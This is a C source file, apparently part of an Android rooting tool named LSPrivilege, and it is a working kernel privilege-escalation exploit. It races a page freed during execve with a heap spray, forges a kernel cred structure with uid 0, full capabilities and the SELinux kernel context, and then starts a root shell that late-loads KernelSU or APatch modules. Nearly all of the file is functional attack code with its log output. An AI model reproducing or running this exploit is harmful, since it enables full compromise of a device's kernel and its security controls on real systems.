        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = (site0 && g_site_static) ? (site0 - g_site_static) : g_cfg_slide;
    (void)site0;

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb8 > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + 0xb8 <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            /* c[0]=A (usage), c[1]=uid/gid will be dirtied by rb erase,
             * c[2]=suid/sgid = target, both fixed by later zero plants. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            c[5] = 0; /* securebits */
            for (int i = 6; i <= 10; i++)
                c[i] = g_fullcap; /* inh/prm/eff/bset/ambient */
            *(unsigned long long *)(payload + off + 0x80) =
                page + blob; /* security */
            *(unsigned long long *)(payload + off + 0x88) =
                g_image_base + g_root_user_off + g_slide;
            *(unsigned long long *)(payload + off + 0x90) =
                g_image_base + g_init_user_ns_off + g_slide;
            *(unsigned long long *)(payload + off + 0x98) =
                g_image_base + g_init_ucounts_off + g_slide;
            *(unsigned long long *)(payload + off + 0xa0) =
                g_image_base + g_init_groups_off + g_slide;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start the spray before releasing the race: the victim page is freed
     * during execve, before the target reaps as a zombie, so waiting for the
     * zombie would miss the free window and lose the page to other callers.
     */
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/* Read the LKM before the fake cred is installed.  The child still has its
 * real shell cred here, so /data/local/tmp is readable; the bytes stay in
 * this process and are patched/loaded after the fake cred is installed. */

/* ------------------------------------------------------------------------
 * LSPrivilege integration: configuration, setup, one write, and the child
 * protocol. Everything above is the ported standalone chain.
 * ---------------------------------------------------------------------- */

static void apply_config(const struct ptimer_config *config)
{
    g_timer_site_low21 = config->timer_site_low21;
    g_site_static = config->timer_site_static;
    g_timer_alloc_size = config->timer_alloc_size;
    g_cred_req_size = config->cred_req_size;
    g_cred_alloc_size = config->cred_alloc_size;
    g_task_alloc_size = config->task_alloc_size;
    g_copy_process_low21 = config->copy_process_low21;
    g_cfg_slide = config->slide;
    g_image_base = config->image_base;
    g_root_user_off = config->root_user_off;
    g_init_user_ns_off = config->init_user_ns_off;
    g_init_ucounts_off = config->init_ucounts_off;
    g_init_groups_off = config->init_groups_off;
    g_fullcap = config->fullcap;
    g_cpu = config->cpu;
}

int ptimer_setup(const struct ptimer_config *config)
{
    struct rlimit rl;

    apply_config(config);
    if (g_setup_done) return 0;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (!getrlimit(RLIMIT_NOFILE, &rl)) {
        rl.rlim_cur = rl.rlim_max;
        if (rl.rlim_cur > 65536)
            rl.rlim_cur = 65536;
        (void)setrlimit(RLIMIT_NOFILE, &rl);
    }
    pin(g_cpu);
    logf("[+] ptimer setup pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);
    if (!g_raw) {
        g_raw = malloc(48u << 20);
        if (!g_raw) {
            logf("[-] ptimer raw buffer allocation failed\n");
            return -1;
        }
    }
    if (discover_page_types(g_raw) != 0) {
        logf("[-] ptimer page ids discovery failed\n");
        return -1;
    }
    if (!calibrate_base(g_raw)) {
        logf("[-] ptimer base calibration failed\n");
        return -1;
    }
    prefill_timers(PREFILL_TIMERS);
    ensure_pool();
    ensure_raw();
    g_setup_done = 1;
    logf("[+] ptimer setup complete base=%#llx slide=%#llx\n", g_base, g_slide);
    return 0;
}

uint64_t ptimer_slide(void)
{
    return g_slide;
}

uint64_t ptimer_last_plant(void)
{
    return g_last_plant;
}

int ptimer_retain_pages(void)
{
    pid_t keeper = fork();

    if (keeper < 0)
        return -1;
    if (keeper == 0) {
        pin(g_cpu);
        for (;;)
            pause();
    }
    logf("[i] page keeper pid=%d holds the reclaimed pages\n", (int)keeper);
    return 0;
}

int ptimer_write(const struct ptimer_config *config, uint64_t target, int fake)
{
    struct plant_res result;

    apply_config(config);
    memset(&result, 0, sizeof(result));
    g_last_plant = 0;
    if (stage_write((unsigned long long)target, fake ? 2 : 0, "", g_raw,
                    &result) != 0) {
        return -1;
    }
    if (result.ok) g_last_plant = result.A;
    return 0;
}

static int ptimer_spawn_once(const struct ptimer_config *config,
                             const char *root_script, pid_t *out_pid,
                             uint64_t *out_task, uint64_t *out_cred,
                             int *out_cmd_write, int *out_uid_read)
{
    int cmd[2], uid[2];
    unsigned long long cred = 0, task = 0;
    int hello = 0;

    if (pipe(cmd) || pipe(uid))
        return -1;
    trace_start();
    pid_t child = fork();
    if (child < 0) {
        close(cmd[0]); close(cmd[1]); close(uid[0]); close(uid[1]);
        return -1;
    }
    if (child == 0) {
        int c2, u2;
        char cpu_buf[12];

        close(cmd[1]);
        close(uid[0]);
        c2 = fcntl(cmd[0], F_DUPFD, 20);
        u2 = fcntl(uid[1], F_DUPFD, 20);
        if (c2 < 0 || u2 < 0)
            _exit(125);
        close(cmd[0]);
        close(uid[1]);
        dup2(c2, 3);
        close(c2);
        dup2(u2, 4);
        close(u2);
        snprintf(cpu_buf, sizeof(cpu_buf), "%d", g_cpu);
        {
            const char *script = root_script ? root_script : "";
            char *const av[] = {(char *)"/proc/self/exe", (char *)"--ptimer-child",
                                (char *)script, cpu_buf, NULL};
            execve("/proc/self/exe", av, environ);
        }
        _exit(127);
    }
    close(cmd[0]);
    close(uid[1]);
    usleep(50000);
    trace_stop();
    {
        long n = read_cpu(g_cpu, g_raw, 48u << 20);
        if (n > 0) {
            unsigned long long site = 0;
            (void)scan_cred_allocs(g_raw, (size_t)n, (int)child, &site, &cred);
            (void)scan_task_allocs(g_raw, (size_t)n, getpid(), &task);
            if (site && g_site_static)
                g_slide = site - g_site_static;
            else
                g_slide = config->slide;
            (void)site;
        }
    }
    {
        struct pollfd pf = {.fd = uid[0], .events = POLLIN};
        if (poll(&pf, 1, 2000) > 0)
            (void)!read(uid[0], &hello, sizeof(hello));
    }
    if (!cred || !task || hello != CHILD_HELLO) {
        logf("[-] ptimer child spawn failed child=%d cred=%#llx task=%#llx hello=%#x\n",
             (int)child, cred, task, (unsigned)hello);
        close(cmd[1]);
        close(uid[0]);
        kill(child, SIGKILL);
        waitpid(child, NULL, 0);
        return -1;
    }
    (void)config;
    *out_pid = child;
    *out_task = task;
    *out_cred = cred;
    *out_cmd_write = cmd[1];
    *out_uid_read = uid[0];
    logf("[cred] child=%d cred=%#llx task=%#llx\n", (int)child, cred, task);
    return 0;
}

int ptimer_spawn_child(const struct ptimer_config *config, const char *root_script,
                       pid_t *pid, uint64_t *task, uint64_t *cred,
                       int *cmd_write, int *uid_read)
{
    for (int attempt = 1; attempt <= 4; attempt++) {
        if (ptimer_spawn_once(config, root_script, pid, task, cred, cmd_write,
                              uid_read) == 0) {
            return 0;
        }
        logf("[-] ptimer child attempt %d failed, retrying\n", attempt);
    }
    return -1;
}

static void child_seccomp_probe(void)
{
    int probe_pipe[2];
    uint32_t code = 0xffffffffu;

    if (pipe(probe_pipe) == 0) {
        pid_t probe = fork();
        if (probe == 0) {
            close(probe_pipe[0]);
            signal(SIGSYS, SIG_DFL);
            errno = 0;
            long r = syscall(__NR_finit_module, 0, 0, 0);
            uint32_t out = (r == 0) ? 0u : (uint32_t)errno;
            (void)!write(probe_pipe[1], &out, sizeof(out));
            _exit(0);
        }
        close(probe_pipe[1]);
        {
            int st = 0;
            if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                if (read(probe_pipe[0], &code, sizeof(code)) !=
                    (ssize_t)sizeof(code)) {
                    code = 0xfffffffeu;
                }
            } else {
                code = 0xfffffffdu;
            }
        }
        close(probe_pipe[0]);
    }
    (void)!write(4, &code, sizeof(code));
}

void ptimer_child_main(const char *root_script, int cpu)
{
    int hello = CHILD_HELLO;
    char ch;

    g_cpu = cpu;
    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != (ssize_t)sizeof(hello))
        _exit(130);
    for (;;) {
        if (read(3, &ch, 1) != 1)
            _exit(0);
        if (ch == 'C') {
            uint32_t uid = (uint32_t)getuid();
            (void)!write(4, &uid, sizeof(uid));
        } else if (ch == 'F') {
            child_seccomp_probe();
        } else if (ch == 'G' || ch == 'X') {
            break;
        } else if (ch == 'P') {
            for (;;)
                pause();
        }
    }
    if (getuid() != 0)
        _exit(1);
    {
        struct rlimit nl;
        int32_t fd_limit = 1024;
        if (getrlimit(RLIMIT_NOFILE, &nl) == 0 && nl.rlim_cur != RLIM_INFINITY &&
            nl.rlim_cur <= 1048576)
            fd_limit = (int32_t)nl.rlim_cur;
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0)
                (void)fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
    }
    /* Handoff: fork first so the worker owns a normalized real cred (the
     * standalone chain's fork+exec path), then run the manager daemon from a
     * shell. Direct execve from the raw fake cred hangs this build.
     *
     * KernelSU: ksud late-loads its matching module.
     * APatch: apd late-load is its jailbreak mode and needs the KernelPatch
     * module; the manager extracts it to its files dir, otherwise read it
     * out of the manager APK (assets/androidNN-X.Y_kernelpatch.ko). */
    {
        struct utsname uts;
        char kmi[32] = "android15-6.6";
        char command[1200];
        char manager_pkg[128];
        if (uname(&uts) == 0) {
            const char *android = strstr(uts.release, "android");
            int major = 0, minor = 0;
            if (android && sscanf(uts.release, "%d.%d", &major, &minor) == 2) {
                char level[8] = {0};
                int n = 0;
                const char *p = android + 7;
                while (n < 7 && *p >= '0' && *p <= '9') level[n++] = *p++;
                snprintf(kmi, sizeof(kmi), "android%s-%d.%d", level, major,
                         minor);
            }
        }
        const char *daemon = root_script ? root_script : "/data/adb/ksu/bin/ksud";
        size_t daemon_len = strlen(daemon);
        int is_apatch = (daemon_len >= 9 &&
                         strcmp(daemon + daemon_len - 9, "libapd.so") == 0) ||
                        (daemon_len >= 4 &&
                         strcmp(daemon + daemon_len - 4, "/apd") == 0);
        /* /data/app/<hash>/<package>-<suffix>/lib/... carries the manager
         * package; "auto" mode may pick any manager, so never hardcode it. */
        snprintf(manager_pkg, sizeof(manager_pkg), "%s",
                 is_apatch ? "me.bmax.apatch" : "me.weishu.kernelsu");
        {
            const char *app_dir = strstr(daemon, "/data/app/");
            if (app_dir != NULL) {
                const char *pkg = strchr(app_dir + 10, '/');
                if (pkg != NULL) {
                    pkg++;
                    const char *dash = strchr(pkg, '-');
                    size_t len = dash != NULL ? (size_t)(dash - pkg) : strcspn(pkg, "/");
                    if (len > 0 && len < sizeof(manager_pkg)) {
                        memcpy(manager_pkg, pkg, len);
                        manager_pkg[len] = '\0';
                    }
                }
            }
        }
        if (is_apatch) {
            char apk[512];
            const char suffix[] = "/lib/arm64/libapd.so";
            size_t suffix_len = sizeof(suffix) - 1;
            if (daemon_len > suffix_len &&
                strcmp(daemon + daemon_len - suffix_len, suffix) == 0) {
                snprintf(apk, sizeof(apk), "%.*s/base.apk",
                         (int)(daemon_len - suffix_len), daemon);
            } else {
                apk[0] = '\0';
            }
            snprintf(command, sizeof(command),
                     "KO=/data/data/%s/files/kernelpatch.ko; "
                     "[ -r \"$KO\" ] || { [ -n \"%s\" ] && unzip -p \"%s\" "
                     "assets/%s_kernelpatch.ko > /data/local/tmp/.lsprivilege_kpatch.ko "
                     "&& KO=/data/local/tmp/.lsprivilege_kpatch.ko; }; "
                     "\"%s\" late-load --module \"$KO\" --kmi %s --package-name "
                     "%s",
                     manager_pkg, apk, apk, kmi, daemon, kmi, manager_pkg);
        } else {
            snprintf(command, sizeof(command),
                     "\"%s\" late-load --kmi %s --allow-shell --package-name "
                     "%s",
                     daemon, kmi, manager_pkg);
        }
        {
            pid_t worker = fork();
            if (worker == 0) {
                (void)setsid();
                execl("/system/bin/sh", "sh", "-c", command,
                      (char *)NULL);
                _exit(1);
            }
        }
    }
    for (;;)
        pause();
}
